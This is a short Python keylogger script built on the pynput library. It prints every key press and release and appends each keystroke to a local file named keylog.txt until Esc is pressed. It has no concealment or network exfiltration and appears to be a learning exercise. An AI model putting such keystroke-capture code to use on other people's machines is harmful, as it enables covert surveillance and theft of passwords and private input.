import pynput
from pynput import keyboard
from pynput.keyboard import Key, Listener

count = 0
keys = []

def on_press(key):
    global keys, count
    print(f'Key {key} pressed')
    keys.append(key)
    count += 1

    if count >= 1:
        count = 0
        write_to_file(keys)
        keys = []

def write_to_file(key):
    with open("keylog.txt", "a") as f:
        f.write(f"{key}\n") 


def on_release(key):
    print(f'Key {key} released')
    if key == Key.esc:
        # Stop listener
        return False
    
# Collect events until released
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
